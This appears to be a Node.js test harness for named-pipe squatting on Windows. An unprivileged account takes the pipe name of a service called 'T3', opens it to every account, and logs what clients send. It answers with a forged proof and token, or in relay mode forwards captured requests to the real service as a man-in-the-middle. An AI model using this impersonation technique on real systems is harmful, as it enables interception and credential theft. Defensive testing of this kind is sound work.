// As the Free-time account: takes the name of one of T3's pipes, notes everything it is sent, and answers as a T3 would.
// "relay": lets go of the name after the first question, waits for the real T3, and tries to have it answer that question.
import * as NodeFS from "node:fs";
import * as NodeNet from "node:net";
const [, , base, name, mode] = process.argv;
const note = (o) =>
  NodeFS.appendFileSync(base + "\\out\\taken.txt", JSON.stringify({ ...o, at: Date.now() }) + "\n");
const flag = (f) => NodeFS.writeFileSync(`${base}\\out\\${f}`, "x");
const server = NodeNet.createServer((victim) => {
  victim.on("error", (e) => note({ victim: e.code }));
  victim.on("close", () => note({ victim: "gone" }));
  victim.on("data", (chunk) => {
    note({ got: String(chunk) });
    if (mode !== "relay") {
      victim.write(`t3-proof ${"0".repeat(64)}\n{"token":"somebody-elses"}\n`);
      return;
    }
    server.close();
    flag("released");
    const until = Date.now() + 35_000;
    // Its open connection to the command keeps the name from the real T3: in the end it has to let go.
    setTimeout(() => victim.destroy(), 20_000);
    const ask = () => {
      if (!NodeFS.existsSync(base + "\\out\\t3-up")) return void setTimeout(ask, 50);
      const real = NodeNet.connect(name);
      real.on("connect", () => {
        note({ real: "connected" });
        real.write(chunk, (e) =>
          note({ real: e ? "write refused " + e.code : "question written" }),
        );
      });
      real.on("data", (d) => {
        note({ real: "answered", text: String(d) });
        victim.write(d);
      });
      real.on("error", (e) => {
        note({ real: "refused " + e.code });
        if (Date.now() < until) setTimeout(ask, 300);
      });
    };
    ask();
  });
});
server.on("error", (e) => note({ listen: e.code }));
// Open to every account, as a thief would make it: with Windows' usual rights no other account could even connect.
server.listen({ path: name, readableAll: true, writableAll: true }, () => {
  note({ listen: "taken as " + process.env.USERNAME });
  flag("listening");
});
setTimeout(() => process.exit(0), 45_000);
